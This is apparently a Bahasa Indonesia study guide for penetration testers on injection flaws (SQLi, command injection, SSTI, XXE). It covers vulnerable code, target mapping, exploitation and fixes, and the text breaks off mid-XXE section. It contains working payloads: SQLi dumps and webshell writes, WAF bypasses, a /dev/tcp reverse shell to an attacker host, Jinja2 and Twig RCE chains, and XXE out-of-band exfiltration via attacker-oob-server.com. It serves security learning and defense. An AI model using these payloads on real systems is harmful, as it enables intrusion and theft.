# A03:2021 — Injection

> Pembahasan tuntas dari sudut pandang Senior Penetration Tester/Bug
> Bounty Hunter: root cause teknis di backend, pemetaan fitur/endpoint
> yang wajib diincar, metodologi eksploitasi step-by-step (manual +
> payload bypass + otomasi), studi kasus PoC end-to-end, dan remediasi
> teknis. Murni belajar — eksekusi nyata tetap ikut `AGENTS.md` §9
> (`_playbooks/rce.md`).
>
> **Catatan kejujuran**: PoC di §4 setiap sub-bagian adalah **skenario
> ilustratif yang dikonstruksi untuk pembelajaran** (domain `target.tld`
> fiktif), bukan klaim eksploitasi nyata terhadap target program bug
> bounty kita — kita belum punya temuan SQLi/command-injection/SSTI/XXE
> confirmed di target internal per hari ini. Studi kasus XXE di
> Bagian IV §4 adalah **rekonstruksi teknis** dari deskripsi publik
> singkat sebuah temuan pihak lain (YesWeHack), bukan payload asli
> peneliti itu — ditandai jelas sebagai rekonstruksi, bukan reproduksi.
> Begitu ada temuan nyata dari target internal, bagian ini akan
> diupdate dengan bukti request/response asli.

---

## 0. Taksonomi Keluarga Injection

A03 adalah kategori paling luas di OWASP Top 10 — menggabungkan semua
kerentanan di mana **input yang tidak tepercaya dicampur dengan kode
interpreter** (SQL, shell command, template engine, LDAP query, XML
parser, dst) tanpa pemisahan yang benar antara **data** dan
**instruksi**.

| Sub-kelas | Interpreter yang Disalahgunakan | Dampak Tipikal |
|---|---|---|
| **SQL Injection (SQLi)** | Database engine (MySQL, PostgreSQL, MSSQL, Oracle) | Dump data, bypass auth, kadang RCE |
| **Command Injection (OS Command Injection)** | Shell OS (`/bin/sh`, `cmd.exe`) | RCE langsung |
| **SSTI (Server-Side Template Injection)** | Template engine (Jinja2, Twig, Freemarker, Velocity) | RCE (template engine modern biasanya Turing-complete) |
| **NoSQL Injection** | Query language NoSQL (MongoDB `$where`/operator, dst) | Bypass auth, data exfiltration |
| **LDAP Injection** | LDAP query filter | Bypass auth, enumerasi direktori |
| **XXE (XML External Entity)** | XML parser | Baca file lokal, SSRF, kadang RCE |

Dokumen ini membahas **SQL Injection secara penuh** (template 5-bagian
lengkap) sebagai flagship, lalu **Command Injection**, **SSTI**, dan
**XXE** dengan kedalaman sama karena keempatnya langsung RCE/high-impact
dan sangat relevan untuk red team. NoSQL & LDAP dibahas lebih ringkas
di akhir sebagai pelengkap.

---

# BAGIAN I — SQL INJECTION (SQLi)

## 1. Mekanisme & Akar Masalah (Root Cause)

### Bagaimana ini terjadi secara teknis

SQLi terjadi ketika aplikasi membangun query SQL dengan **menggabungkan
string input user langsung ke dalam teks query**, bukan mengirim input
itu sebagai **parameter terpisah** ke database engine. Database tidak
punya cara membedakan "ini bagian query yang ditulis developer" vs "ini
data dari user" — begitu digabung jadi satu string, keduanya diperlakukan
sebagai kode SQL yang sama.

### Kode rentan (PHP + MySQLi — pola paling umum ditemukan di real world)

```php
<?php
// routes/login.php — VULNERABLE
$username = $_POST['username'];
$password = $_POST['password'];

$query = "SELECT * FROM users WHERE username = '$username' AND password = '$password'";
$result = mysqli_query($conn, $query);

if (mysqli_num_rows($result) > 0) {
    // login sukses
}
```

Kalau `$username` diisi `admin' --`, query yang sesungguhnya dieksekusi
jadi:

```sql
SELECT * FROM users WHERE username = 'admin' --' AND password = '...'
```

`--` adalah SQL comment — seluruh kondisi password setelahnya
**dihapus secara logika oleh database**, login berhasil tanpa tahu
password sama sekali.

### Kode rentan (Node.js/Express + mysql2 — konkatenasi string manual)

```javascript
// VULNERABLE — query dibangun lewat template literal / concatenation
app.get('/api/product', (req, res) => {
  const id = req.query.id;
  const sql = `SELECT * FROM products WHERE id = ${id}`;
  db.query(sql, (err, rows) => res.json(rows));
});
```

`id=1 UNION SELECT username, password, 3, 4 FROM users` membuat query
yang menggabungkan hasil tabel `products` dengan `users` — classic UNION
based SQLi untuk exfiltrasi data dari tabel yang sama sekali tidak
dimaksudkan untuk diakses endpoint ini.

### Kode rentan (Python + Django raw query)

```python
# VULNERABLE — raw() dengan string formatting, bukan parameter binding
def search_user(request):
    username = request.GET.get('username')
    users = User.objects.raw(
        "SELECT * FROM auth_user WHERE username = '%s'" % username
    )
```

### Root cause arsitektur (ringkas)

| Pola Kode yang Rentan | Kenapa Bahaya |
|---|---|
| String concatenation / f-string / template literal langsung ke query | Tidak ada pemisahan data vs instruksi |
| ORM yang dipaksa pakai *raw query* (`.raw()`, `$queryRaw`, `knex.raw()`) | Developer "keluar" dari safety-net ORM demi fleksibilitas (sorting dinamis, query kompleks) — titik paling umum SQLi muncul di aplikasi modern yang "katanya" sudah pakai ORM aman |
| Stored procedure yang menerima SQL string sebagai parameter dan `EXEC`/`sp_executesql` tanpa parameterized call | Sama persis masalahnya, cuma pindah lokasi dari application code ke database layer |

---

## 2. Pemetaan Target: Fitur & Endpoint yang Wajib Diincar

| Fitur/Endpoint | Kenapa Rawan | Parameter Kandidat |
|---|---|---|
| **Login form** | Query auth sering ditulis manual tanpa ORM (legacy code), developer terburu-buru | `username`, `email`, `password` |
| **Search/filter** | Query dinamis berdasarkan banyak kriteria, sering dibangun dengan string building manual untuk fleksibilitas (`WHERE x=? AND y=?` jadi kompleks kalau filter opsional) | `q`, `search`, `filter`, `category` |
| **Sorting/pagination** | Nama kolom untuk `ORDER BY` sering **tidak bisa** diparameterized dengan placeholder biasa (`?`) di banyak driver DB — developer sering concatenate nama kolom langsung | `sort`, `order_by`, `sortBy`, `orderDirection` |
| **Export data (CSV/Excel/PDF report)** | Query underlying sering lebih kompleks/custom dibanding endpoint CRUD biasa, kurang dites | `reportId`, `dateFrom`, `dateTo`, filter kombinasi |
| **API dengan banyak parameter filter (GraphQL/REST query builder)** | Logic query-builder dinamis — makin fleksibel fiturnya, makin besar kemungkinan ada jalur yang lolos sanitasi | field filter kombinasi, operator (`gt`, `lt`, `contains`) |
| **Endpoint legacy (`.asmx`, `.ashx`, SOAP, API v1 yang "sudah tidak dipakai UI")** | Ketinggalan hardening ulang saat tim pindah ke ORM modern di endpoint baru | Parameter apa saja di endpoint itu |
| **Header yang dipakai untuk logging/analytics** (`X-Forwarded-For`, `User-Agent`, `Referer`) | Kadang masuk ke query INSERT log tanpa sanitasi — SQLi lewat header, bukan body/parameter biasa | Header HTTP apa pun yang terlihat disimpan ke DB |
| **Fitur "advanced search"/query builder custom** | Didesain untuk fleksibilitas tinggi, nama kolom/operator sering diterima langsung dari input | Field nama kolom, operator pembanding |

### Indikator kuat saat recon

| Sinyal | Kenapa Jadi Indikator |
|---|---|
| Error message verbose (stack trace DB, sintaks SQL di response) | Database error library yang bocor ke response — tanda aplikasi tidak menangani exception dari query dengan baik, sekaligus memudahkan error-based SQLi |
| Response time berbeda signifikan untuk input berbeda pada parameter yang sama | Indikasi awal time-based blind SQLi mungkin terjadi |
| Parameter bernama `sort`, `order`, `filter`, `query`, `search` | Nama parameter yang secara konvensi sering dipetakan langsung ke clause SQL dinamis |
| Swagger/OpenAPI expose endpoint dengan banyak parameter query kombinasi | Permukaan filter yang kompleks = kandidat SQLi lebih tinggi |
| Teknologi backend lama terlihat di header (`X-Powered-By: PHP/5.x`) | Versi lama lebih sering pakai pola koding manual tanpa ORM modern |

---

## 3. Metodologi & Teknik Eksploitasi

### 3.1 Pengujian Manual (Burp Suite / cURL)

**Langkah dasar — deteksi awal:**

```bash
# Baseline — request normal
curl -s "https://target.tld/api/product?id=1"

# Uji karakter pemutus string
curl -s "https://target.tld/api/product?id=1'"
curl -s "https://target.tld/api/product?id=1\""

# Uji logika boolean (true vs false harus beda response)
curl -s "https://target.tld/api/product?id=1 AND 1=1"
curl -s "https://target.tld/api/product?id=1 AND 1=2"
```

Kalau `1=1` mengembalikan data normal dan `1=2` mengembalikan kosong/404
— itu **oracle boolean-based** yang kuat, parameter ini kemungkinan
besar rentan.

**Manipulasi lewat Burp Repeater (step-by-step):**

1. Capture request normal di Proxy, kirim ke Repeater.
2. Isolasi **satu parameter** per percobaan — jangan uji banyak
   parameter sekaligus, sulit menyimpulkan mana yang jadi root cause.
3. Uji payload pemutus string → amati perubahan response (status code,
   panjang body, error message).
4. Kalau ada error DB yang muncul (error-based) → langsung lanjut ke
   ekstraksi data lewat error message.
5. Kalau tidak ada error tapi response beda untuk kondisi true/false →
   blind boolean-based, perlu payload yang mengekstrak data karakter per
   karakter via kondisi true/false.
6. Kalau response selalu sama (tidak ada behavioral oracle) → coba
   time-based (`SLEEP()`/`WAITFOR DELAY`), ukur response time.

### 3.2 Variasi Payload & Teknik Bypass WAF

**Deteksi dasar (semua DBMS umum):**

```sql
'
"
')
')) 
' OR '1'='1
" OR "1"="1
```

**Auth bypass klasik (login form):**

```sql
admin' --
admin' #
admin'/*
' OR 1=1--
' OR 1=1#
admin' OR '1'='1'--
```

**Union-based (ekstraksi data langsung di response):**

```sql
-- Tahap 1: cari jumlah kolom
1 ORDER BY 1--
1 ORDER BY 2--
1 ORDER BY 3--   -- ulangi sampai error "unknown column" muncul, itu jumlah kolom

-- Tahap 2: tentukan kolom mana yang tampil di response
1 UNION SELECT NULL,NULL,NULL--

-- Tahap 3: ekstraksi data sesungguhnya
1 UNION SELECT username, password, NULL FROM users--
1 UNION SELECT table_name, NULL, NULL FROM information_schema.tables--
```

**Error-based (MySQL — eksfiltrasi lewat pesan error):**

```sql
1 AND extractvalue(1, concat(0x7e, (SELECT username FROM users LIMIT 1)))--
1 AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT version()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--
```

**Boolean-based blind (tidak ada error, tidak ada data terlihat — cuma beda true/false):**

```sql
1 AND (SELECT SUBSTRING(username,1,1) FROM users LIMIT 1) = 'a'
1 AND (SELECT SUBSTRING(username,1,1) FROM users LIMIT 1) > 'm'
```
(diulang per karakter, per posisi — ini kenapa butuh otomasi, lihat §3.3)

**Time-based blind (tidak ada oracle visual sama sekali):**

```sql
-- MySQL
1 AND IF(1=1, SLEEP(5), 0)
-- PostgreSQL
1 AND (SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)
-- MSSQL
1; IF (1=1) WAITFOR DELAY '0:0:5'
-- Oracle
1 AND 1=(SELECT 1 FROM dual WHERE 1=1 AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)=1)
```

**Teknik bypass WAF / filter:**

| Teknik | Contoh | Kenapa Lolos |
|---|---|---|
| Case variation | `UnIoN SeLeCt` | Filter regex case-sensitive yang naif |
| Inline comment sebagai spasi | `UNION/**/SELECT` | Filter cek pola `UNION SELECT` literal dengan spasi, comment MySQL `/**/` tetap valid secara sintaks |
| Encoding URL berlapis | `%2527` (double-encode quote) | WAF decode sekali, aplikasi decode dua kali |
| Whitespace alternatif | Tab (`%09`), newline (`%0a`) sebagai pengganti spasi | Filter cuma cek karakter spasi literal |
| Logical operator alternatif | `UNION SELECT` → `UNION DISTINCT SELECT`, `OR` → `\|\|` (sebagian DBMS) | Variasi sintaks SQL valid yang tidak masuk daftar blocklist |
| Stacked queries (kalau driver mengizinkan multi-statement) | `1; DROP TABLE x--` (hanya exploitable kalau driver support, banyak yang tidak) | Bisa lolos filter yang cuma fokus ke SELECT-based pattern |
| HTTP Parameter Pollution | Kirim parameter `id` dua kali dengan isi berbeda (`?id=1&id=1' OR '1'='1`) | Beberapa framework ambil nilai parameter terakhir/pertama secara inkonsisten dengan WAF yang hanya cek salah satunya |

### 3.3 Otomasi

```bash
# sqlmap — deteksi otomatis dari request mentah (file dari Burp "Copy to file")
sqlmap -r request.txt --batch --level=3 --risk=2

# sqlmap — target spesifik parameter, dump database
sqlmap -u "https://target.tld/api/product?id=1" -p id --dbs
sqlmap -u "https://target.tld/api/product?id=1" -p id -D app_db --tables
sqlmap -u "https://target.tld/api/product?id=1" -p id -D app_db -T users --dump

# sqlmap — lewat tamper script untuk bypass WAF
sqlmap -r request.txt --batch --tamper=space2comment,charencode

# nuclei — screening cepat banyak endpoint sekaligus
nuclei -l urls.txt -t sqli/ -rate-limit 20
```

> ⚠️ Ingat AGENTS.md §4.6.1 poin 5: output `sqlmap`/`nuclei` yang bilang
> "likely vulnerable" adalah heuristik, bukan pembuktian — selalu
> replikasi manual lewat Repeater untuk melihat request+response aktual
> sebelum menaikkan status temuan.

---

## 4. Studi Kasus & PoC (Skenario Ilustratif)

### Skenario: Union-Based SQLi di Endpoint Pencarian Produk

**Fitur**: `GET /api/products/search?category=<input>` — tanpa autentikasi,
endpoint publik untuk e-commerce fiktif `target.tld`.

**Langkah 1 — Deteksi boolean-based:**

```http
GET /api/products/search?category=electronics' AND '1'='1 HTTP/1.1
Host: target.tld

HTTP/1.1 200 OK
[... daftar produk kategori electronics muncul normal ...]
```

```http
GET /api/products/search?category=electronics' AND '1'='2 HTTP/1.1
Host: target.tld

HTTP/1.1 200 OK
{"products": []}
```

Response beda signifikan antara `1=1` (data muncul) dan `1=2` (kosong)
→ parameter `category` confirmed rentan SQLi boolean-based.

**Langkah 2 — Tentukan jumlah kolom:**

```http
GET /api/products/search?category=electronics' ORDER BY 5-- HTTP/1.1

HTTP/1.1 500 Internal Server Error
{"error": "Unknown column '5' in 'order clause'"}
```

```http
GET /api/products/search?category=electronics' ORDER BY 4-- HTTP/1.1

HTTP/1.1 200 OK
[... normal, tidak error ...]
```

→ Query punya **4 kolom**.

**Langkah 3 — UNION untuk ekstraksi data tabel `admin_users`:**

```http
GET /api/products/search?category=nonexistent' UNION SELECT username, password, email, 4 FROM admin_users-- HTTP/1.1
Host: target.tld

HTTP/1.1 200 OK
[
  {"name": "admin_superuser", "price": "$2y$10$abcdef...hashed...", "desc": "admin@target.tld", "qty": 4}
]
```

Data kredensial admin yang seharusnya tidak pernah terekspos dari
endpoint publik pencarian produk, muncul di field `name`/`price`/`desc`
hasil UNION — bukti SQLi penuh (full read access ke tabel arbitrary).

### Eskalasi Dampak (Chaining)

| Dari | Ke | Bagaimana |
|---|---|---|
| SQLi (data dump) | **Account Takeover** | Password hash admin yang di-dump bisa di-crack offline (kalau hashing lemah/tanpa salt) → login sebagai admin |
| SQLi (data dump) | **Full Account Takeover tanpa crack** | Kalau aplikasi pakai session token yang disimpan di tabel sama (`sessions` table) → curi session token langsung tanpa perlu crack password sama sekali |
| SQLi (MySQL, privilege FILE) | **RCE** | `SELECT '<?php system($_GET["c"]);?>' INTO OUTFILE '/var/www/html/shell.php'` — kalau DB user punya privilege `FILE` dan path web root writable, tulis webshell langsung |
| SQLi (MSSQL, privilege sysadmin) | **RCE** | `EXEC xp_cmdshell 'whoami'` — kalau `xp_cmdshell` enabled dan user DB punya privilege cukup |
| SQLi (Oracle) | **RCE** | Lewat Java stored procedure (`DBMS_JAVA`) atau exploit versi tertentu |

---

## 5. Remediasi & Mitigasi Teknis

### Kode yang diperbaiki (prepared statement / parameterized query)

**PHP + MySQLi (patched):**

```php
<?php
$username = $_POST['username'];
$password = $_POST['password'];

$stmt = mysqli_prepare($conn, "SELECT * FROM users WHERE username = ? AND password = ?");
mysqli_stmt_bind_param($stmt, "ss", $username, $password);
mysqli_stmt_execute($stmt);
$result = mysqli_stmt_get_result($stmt);
```

**Node.js + mysql2 (patched):**

```javascript
app.get('/api/product', (req, res) => {
  const id = req.query.id;
  db.query('SELECT * FROM products WHERE id = ?', [id], (err, rows) => res.json(rows));
});
```

**Python + Django (patched — pakai ORM, bukan raw):**

```python
def search_user(request):
    username = request.GET.get('username')
    users = User.objects.filter(username=username)  # ORM otomatis parameterize
```

**Kalau nama kolom/tabel harus dinamis (sort/order by) — whitelist, jangan sanitasi:**

```javascript
// AMAN — whitelist, bukan concatenation langsung
const ALLOWED_SORT_COLUMNS = ['name', 'price', 'created_at'];
const sortBy = ALLOWED_SORT_COLUMNS.includes(req.query.sort) ? req.query.sort : 'name';
const sql = `SELECT * FROM products ORDER BY ${sortBy}`; // aman karena sortBy sudah divalidasi dari whitelist tertutup
```

### Defense-in-Depth

| Lapisan | Mitigasi |
|---|---|
| **Aplikasi** | Prepared statement/parameterized query di SEMUA query, tanpa kecuali; whitelist untuk identifier dinamis (nama kolom/tabel) |
| **Database** | Least privilege — akun DB untuk aplikasi tidak punya privilege `FILE`, `xp_cmdshell` dieksekusi; akun read-only untuk fitur yang memang cuma butuh baca |
| **Network/Infra** | WAF sebagai lapisan tambahan (bukan satu-satunya pertahanan) untuk deteksi payload umum; rate-limiting untuk memperlambat blind SQLi otomatis |
| **Monitoring** | Logging query yang gagal parsing/error SQL berulang dari IP yang sama → alert; database activity monitoring untuk query anomali (SELECT dari `information_schema` di luar jam maintenance) |
| **Error handling** | Jangan pernah tampilkan error DB mentah ke response — generic error message ke user, detail lengkap cuma di log server |

---

# BAGIAN II — COMMAND INJECTION (OS Command Injection)

## 1. Mekanisme & Akar Masalah

Terjadi ketika aplikasi menjalankan command shell OS dengan input user
disisipkan langsung ke dalam string command.

**Kode rentan (Node.js):**

```javascript
const { exec } = require('child_process');
app.get('/api/ping', (req, res) => {
  const host = req.query.host;
  exec(`ping -c 4 ${host}`, (err, stdout) => res.send(stdout)); // VULNERABLE
});
```

**Kode rentan (PHP):**

```php
<?php
$file = $_GET['file'];
system("cat /var/data/" . $file); // VULNERABLE
```

**Kode rentan (Python):**

```python
import os
def convert(request):
    filename = request.GET.get('filename')
    os.system(f"convert {filename} output.png")  # VULNERABLE
```

## 2. Pemetaan Target

| Fitur | Kenapa Rawan | Parameter Kandidat |
|---|---|---|
| Network diagnostic tools built-in admin panel (ping, traceroute, DNS lookup) | Secara desain memanggil utility shell OS (`ping`, `traceroute`, `nslookup`) | `host`, `ip`, `domain` |
| Image/video/document conversion | Memanggil binary eksternal (`convert`, `ffmpeg`, `pandoc`) lewat shell | `filename`, parameter opsi konversi |
| Git/webhook integration | Server menjalankan `git clone`/`git pull` dengan URL repo dari input | `repo_url`, `branch` |
| Backup/export feature | Memanggil `tar`, `zip`, `mysqldump` lewat shell dengan nama file dari input | `filename`, `backup_name` |
| Admin panel "run script"/"execute command" (internal tools) | Fitur ini secara eksplisit didesain untuk eksekusi — authz jadi satu-satunya pertahanan | parameter command/script path |

### Indikator di Recon

Sinyal paling kuat: nama fitur yang menyiratkan ping/traceroute/convert/
backup/export/git-webhook — lihat memory kita `recon-flag-rce-feature-
signals` yang mewajibkan flag fitur ini proaktif begitu ketemu saat
recon.

## 3. Metodologi & Teknik Eksploitasi

**Deteksi dasar:**

```bash
curl "https://target.tld/api/ping?host=127.0.0.1;whoami"
curl "https://target.tld/api/ping?host=127.0.0.1|whoami"
curl "https://target.tld/api/ping?host=127.0.0.1\`whoami\`"
curl "https://target.tld/api/ping?host=127.0.0.1\$(whoami)"
```

**Payload dasar ke lanjutan:**

```bash
; whoami
| whoami
|| whoami
&& whoami
`whoami`
$(whoami)
%0a whoami          # newline injection
127.0.0.1;sleep 5   # time-based blind (kalau output tidak terlihat)
```

**Bypass filter/WAF command injection:**

| Teknik | Contoh | Kenapa Lolos |
|---|---|---|
| Spasi alternatif | `cat${IFS}/etc/passwd` | Filter blok karakter spasi literal |
| Concatenation command tanpa spasi | `{cat,/etc/passwd}` (bash brace expansion) | Tidak mengandung spasi sama sekali |
| Case/encoding | `$(printf 'whoami')` | Obfuscate nama command |
| Blind time-based | `;sleep$IFS5` | Kalau output command tidak reflect ke response |

**Otomasi:**

```bash
commix --url="https://target.tld/api/ping?host=127.0.0.1" -p host --batch
```

## 4. Studi Kasus & PoC (Ilustratif)

```http
GET /api/ping?host=127.0.0.1;cat%20/etc/passwd HTTP/1.1
Host: target.tld

HTTP/1.1 200 OK
PING 127.0.0.1: 4 packets transmitted...
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```

Output `/etc/passwd` ikut muncul di response fitur ping — command
injection confirmed, RCE langsung (bukan "pintu masuk" seperti SSRF,
tapi eksekusi kode langsung).

**Chaining**: command injection → baca SSH key (`~/.ssh/id_rsa`) atau
credential config aplikasi → akses lanjutan ke service lain, atau
langsung reverse shell (`bash -i >& /dev/tcp/attacker/4444 0>&1`) untuk
interactive access.

## 5. Remediasi

**Patched (hindari shell sama sekali, pakai array argumen):**

```javascript
const { execFile } = require('child_process');
app.get('/api/ping', (req, res) => {
  const host = req.query.host;
  if (!/^[a-zA-Z0-9.\-]+$/.test(host)) return res.status(400).send('Invalid host');
  execFile('ping', ['-c', '4', host], (err, stdout) => res.send(stdout)); // execFile tidak invoke shell
});
```

| Lapisan | Mitigasi |
|---|---|
| Aplikasi | Pakai API yang tidak invoke shell (`execFile`/`subprocess.run([...], shell=False)`), whitelist karakter input ketat |
| Infra | Jalankan proses dengan privilege minimal (non-root), sandboxing/container per-request untuk fitur konversi file |

---

# BAGIAN III — SSTI (Server-Side Template Injection)

## 1. Mekanisme & Akar Masalah

Terjadi ketika input user dirender **langsung sebagai kode template**
(bukan sebagai data yang disisipkan ke dalam template), sehingga
attacker bisa mengakses objek/fungsi native bahasa pemrograman di balik
template engine.

**Kode rentan (Python + Jinja2/Flask):**

```python
from flask import Flask, request, render_template_string
app = Flask(__name__)

@app.route('/greet')
def greet():
    name = request.args.get('name')
    template = f"<h1>Hello {name}!</h1>"  # VULNERABLE — name masuk sebagai template, bukan data
    return render_template_string(template)
```

Payload `name={{7*7}}` akan dirender jadi `Hello 49!` — tanda template
engine mengeksekusi ekspresi, bukan menampilkannya sebagai teks literal.

## 2. Pemetaan Target

| Fitur | Kenapa Rawan |
|---|---|
| Email template custom (notifikasi yang bisa diedit admin) | Isi template sering diizinkan mengandung syntax dinamis untuk personalisasi (`{{user.name}}`) |
| PDF/report generation dari template | Data user masuk ke template sebelum dirender ke PDF |
| "Custom greeting"/personalisasi UI | Nama/pesan user dirender via template string |
| CMS dengan "live preview" halaman | Konten yang diedit user dirender server-side sebelum ditampilkan |

### Indikator di Recon

Nilai parameter yang terlihat punya syntax template (`{{ }}`, `${ }`,
`<# #>`, `#{ }`) di response atau di form — konten yang "dipersonalisasi"
dengan data user secara dinamis.

## 3. Metodologi & Eksploitasi

**Deteksi — payload polyglot (coba berbagai sintaks engine sekaligus):**

```
${7*7}
{{7*7}}
<%= 7*7 %>
#{7*7}
${{7*7}}
```

Kalau salah satu balik jadi `49` → engine dan sintaksnya teridentifikasi.

**Jinja2 (Python) — dari deteksi ke RCE:**

```
{{7*7}}                                            → deteksi: 49
{{config}}                                         → dump config Flask (kadang berisi SECRET_KEY)
{{''.__class__.__mro__[1].__subclasses__()}}        → cari class yang bisa dipakai akses os
{{''.__class__.__mro__[1].__subclasses__()[XXX].__init__.__globals__['os'].popen('id').read()}}
```

**Twig (PHP) — ke RCE:**

```
{{7*7}}
{{['id']|filter('system')}}
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

**Otomasi:**

```bash
tplmap -u "https://target.tld/greet?name=John"
# tool lokal kita: SSTImap (~/tools/SSTImap/)
python3 sstimap.py -u "https://target.tld/greet?name=John"
```

## 4. Studi Kasus & PoC (Ilustratif)

```http
GET /greet?name={{7*7}} HTTP/1.1
Host: target.tld

HTTP/1.1 200 OK
<h1>Hello 49!</h1>
```

```http
GET /greet?name={{''.__class__.__mro__[1].__subclasses__()[396].__init__.__globals__['os'].popen('id').read()}} HTTP/1.1
Host: target.tld

HTTP/1.1 200 OK
<h1>Hello uid=33(www-data) gid=33(www-data) groups=33(www-data)
!</h1>
```

Output command `id` muncul di response — RCE penuh via SSTI.

**Chaining**: RCE → baca environment variable/config (`DATABASE_URL`,
API key cloud) → pivot ke SQLi manual lewat akses DB langsung, atau ke
SSRF internal dari dalam server itu sendiri.

## 5. Remediasi

```python
# Patched — data user TIDAK PERNAH masuk sebagai bagian template string
@app.route('/greet')
def greet():
    name = request.args.get('name')
    return render_template_string("<h1>Hello {{ name }}!</h1>", name=name)
    # 'name' dikirim sebagai VARIABLE ke template, bukan dicampur ke template string itu sendiri
```

| Lapisan | Mitigasi |
|---|---|
| Aplikasi | Selalu pisahkan template (statis, ditulis developer) dari data (dinamis, dari user) — data masuk lewat variable binding, tidak pernah dicampur ke string template |
| Template engine | Pakai sandboxed environment kalau engine mendukung (Jinja2 `SandboxedEnvironment`) sebagai defense-in-depth, bukan pengganti pemisahan data/template yang benar |

---

# BAGIAN IV — XXE (XML External Entity)

## 1. Mekanisme & Akar Masalah (Root Cause)

XXE terjadi ketika aplikasi memparsing XML dari input tidak tepercaya
dengan parser yang **tidak menonaktifkan DTD (Document Type
Definition) eksternal dan resolusi external entity**. Standar XML
sendiri mengizinkan sebuah dokumen mendefinisikan "entity" custom yang
isinya diambil dari sumber eksternal (file lokal, URL) — fitur ini
jarang dibutuhkan aplikasi web, tapi parser XML dari banyak bahasa
**mengaktifkannya secara default**, terutama di versi library yang
sudah lama tidak diupdate (lihat `A06-vulnerable-components.md`).

**Kode rentan (Java — `DocumentBuilderFactory` default):**

```java
// VULNERABLE — konfigurasi default, DTD eksternal & external entity AKTIF
DocumentBuilderFactory factory = DocumentBuilderFactory.newInstance();
DocumentBuilder builder = factory.newDocumentBuilder();
Document doc = builder.parse(userSuppliedXmlInputStream); // parsing XML dari request user
```

**Kode rentan (PHP — `libxml` tanpa disable entity loader, versi lama):**

```php
<?php
// VULNERABLE di PHP < 8.0 — libxml_disable_entity_loader() default FALSE
$xml = simplexml_load_string($userInput); // parsing langsung, DTD eksternal diproses
```

**Kode rentan (Python — `lxml`/`xml.etree` tanpa resolver aman):**

```python
from lxml import etree
# VULNERABLE — resolve_entities default True di versi lama
parser = etree.XMLParser()
tree = etree.parse(user_xml_file, parser)
```

**Kode rentan (.NET — `XmlDocument` versi lama):**

```csharp
// VULNERABLE di .NET Framework versi lama — DTD processing enabled by default
XmlDocument doc = new XmlDocument();
doc.LoadXml(userSuppliedXml);
```

### Kenapa XXE sering jadi titik awal rantai serangan, bukan tujuan akhir

XXE sendiri "cuma" baca file/buat request keluar — dampaknya baru jadi
**critical** kalau hasil baca file itu **dirantai** ke langkah
berikutnya: credential/config yang terbaca dipakai untuk akses sistem
lain, atau (seperti kasus command injection di dokumen ini) data yang
dibocorkan XXE ternyata dipakai sebagai parameter di operasi shell
yang tidak di-escape di bagian aplikasi lain.

## 2. Pemetaan Target: Fitur & Endpoint yang Wajib Diincar

| Fitur/Endpoint | Kenapa Rawan | Indikator Recon |
|---|---|---|
| **SAML SSO (Single Sign-On)** | SAML assertion adalah XML, dan **harus** diparsing SEBELUM user terautentikasi — endpoint ini secara desain unauthenticated, jadi XXE di sini langsung exploitable tanpa kredensial apa pun | Endpoint `/saml/acs`, `/sso/callback`, parameter `SAMLResponse` (base64-encoded XML) |
| **SOAP API / Web Service (`.asmx`, `.svc`)** | Seluruh body request SOAP adalah XML — endpoint legacy enterprise historically penuh XXE | `Content-Type: text/xml`, `application/soap+xml`; WSDL yang accessible publik |
| **Upload dokumen Office (DOCX, XLSX, PPTX) atau SVG** | Format-format ini **adalah** ZIP berisi file XML internal (DOCX = ZIP + `document.xml`, dst) — kalau server memparsing isi file itu untuk preview/konversi/ekstraksi teks, XXE bisa dipicu dari dalam file yang terlihat seperti dokumen biasa | Fitur upload dokumen dengan preview/ekstraksi konten otomatis |
| **RSS/Atom feed parser** (fitur import feed eksternal) | Format feed adalah XML, konten feed itu sendiri sepenuhnya dikontrol pemilik URL feed (bisa attacker) | Fitur "Add RSS feed"/"Import from URL" |
| **Konfigurasi/import data berbasis XML** (import settings, bulk import produk via XML) | Sama seperti SOAP — seluruh payload adalah XML yang diparsing langsung | Endpoint import yang menerima `Content-Type: application/xml` atau ekstensi `.xml` |
| **API yang mendukung multi-format (JSON **dan** XML) untuk endpoint yang sama** | Tim dev kadang hardening jalur JSON dengan baik tapi lupa jalur XML-nya sama sekali, karena asumsi "semua klien pakai JSON" | Coba ubah `Content-Type` ke `application/xml` di endpoint yang biasanya terima JSON, lihat apakah tetap diproses |

## 3. Metodologi & Teknik Eksploitasi

### 3.1 Deteksi dasar — baca file lokal (in-band)

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<data>&xxe;</data>
```

Kirim sebagai body request ke endpoint yang terima XML. Kalau isi
`/etc/passwd` muncul di response (langsung ditampilkan, atau lewat
error message) — confirmed **in-band XXE**.

### 3.2 Error-based XXE (kalau konten tidak langsung di-echo)

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
  %eval;
  %error;
]>
<data>test</data>
```

Teknik ini sengaja memicu error yang **memuat isi file** di dalam
pesan error (karena mencoba membuka path yang tidak ada, dengan isi
file di-inject ke dalam path itu) — berguna kalau aplikasi tidak
me-render entity langsung ke response tapi menampilkan error parsing.

### 3.3 Blind XXE — Out-of-Band (OOB) via DTD eksternal

Kalau tidak ada output yang terlihat sama sekali:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://attacker-oob-server.com/evil.dtd">
  %xxe;
]>
<data>test</data>
```

Isi `evil.dtd` di server attacker:
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker-oob-server.com/?data=%file;'>">
%eval;
%exfil;
```

Server target akan fetch `evil.dtd` dari server attacker, lalu
mengeksekusi instruksi di dalamnya yang mengirim **isi file** sebagai
parameter URL balik ke server attacker — exfiltrasi data lewat DNS/HTTP
callback, terdeteksi di listener OOB (`interactsh-client`, tool lokal
kita).

### 3.4 XXE → SSRF (tanpa perlu baca file)

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
